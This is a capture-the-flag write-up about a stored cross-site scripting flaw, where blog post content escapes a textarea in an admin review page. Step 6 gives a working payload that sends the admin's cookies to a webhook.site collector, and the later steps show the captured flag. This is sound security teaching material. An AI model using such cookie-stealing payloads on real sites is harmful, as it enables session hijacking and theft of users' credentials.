# Challenge `Go on and censor my posts` writeup

## Vulnerability
- The website is vulnerable to **Stored Cross-Site Scripting** (Stored XSS), beacuse the malicious payload is stored in the database through the blog post creation form and is later executed when the `admin` opens the submitted feature request.
- Even though the developers attempted to escape user input properly, they failed to consider how the blog post content is rendered inside the HTML structure during the admin review phase.
- When the admin reviews a post, the blog post content is embedded inside a `<textarea>` tag, wich allows an attacker to prematurely break out of the `<textarea>` and inject arbitrary HTML/JavaScript.
- While the content inside a `<textarea>` tag is treated as plain text and not interpreted as HTML, the escaping seems safe; however, closing the tag (`</textarea>` ) itself is not escaped, making possible to exit the tag and inject executable JavaScript on the page that the admin loads in its browser.

## Where
- The vulnerability occurs in the `blog post creation` form, more specifically in the post content field that is rendered with a `<textarea>` tag.

## Impact
- This vulnerability allows an attacker to execute arbitrary JavaScript code in the admin's browser as soon as the admin reviews the submitted blog post.
- By injecting a crafted payload into the blog's crafting form, the attacker can execute malicious scripts in the victim's browser, extract sensitive cookies belonging to the `admin`, as well as exfiltrate these cookies to a controlled server by the attacker for later retrieval and exploitation.

## NOTE
- The admin will only load the post for review after clicking `Update post and send it for admin review`, so simply creating the post is not enough.
- The flag obtained during exploitation was:
```
SSof{I_do_not_get_this_Too_many_weird_characters_Automatic_reject}
```

## Steps to reproduce
1. Open a browser in private/incognito mode to ensure a clean session.

2. Navigate to the URL: `http://ssof2526.challenges.cwte.me:25253`

3. Create a temporary endpoint to collect incoming requests using `Webhook` site (`https://webhook.site`) and get the unique URL to a bin (`https://webhook.site/dfd68f8c-8f78-4bea-a4f8-26158c074ef4`) where the content of the requests performed can be observed.

4. Inspecting the HTML of the site using developer tools, we can observe that the blog post content appears inside a `<textarea>` tag, making it possible to inject HTML by closing the tag. 

5. Create a blog post with a random title to be unique (and to don't have colisions with other blogs already created) like `UwU`, and any placeholder text for the content, for example `test`. Then click in the `Create post` button.

6. Now, modify the post content by injecting the payload that closes the `<textarea>` and executes JavaScript:
```html
</textarea><script>location='https://webhook.site/dfd68f8c-8f78-4bea-a4f8-26158c074ef4/'+document.cookie</script>
```

7. Click in the button `Update post and send it for admin review`, in order to store the payload and trigger execution when the `admin` opens the review page.

8. The website will answer with:
```
Thanks, your post is now under review by our admins.
dcfa237943d4fd7e2a514ca54642efaccd2cdbd5003bfb19a1e70737273e1190
Thanks for contributing! 
```

9. Wait until the `admin` opens the feedback entry. Then, the stored XSS executes in its browser, sending their cookies to the controlled `Webhook` endpoint.

10. Now we can inspect the captured request accessing the server's dashboard:
```
https://webhook.site/#!/view/dfd68f8c-8f78-4bea-a4f8-26158c074ef4/
```
 
11. By inspecting the corresponding `GET` request received on the `Webhook` endpoint, we can extract the admin’s `SECRET` cookie, which contains the flag as the value.
The contents are visible directly in the `GET`'s URL:
```
https://webhook.site/dfd68f8c-8f78-4bea-a4f8-26158c074ef4/SECRET=SSof%7BI_do_not_get_this_Too_many_weird_characters_Automatic_reject%7D
```

12. After decode the `URL encoding` of the `GET`, we can see in plain the cookie `SECRET` and its value:
```
https://webhook.site/dfd68f8c-8f78-4bea-a4f8-26158c074ef4/SECRET=SSof{I_do_not_get_this_Too_many_weird_characters_Automatic_reject}
```

 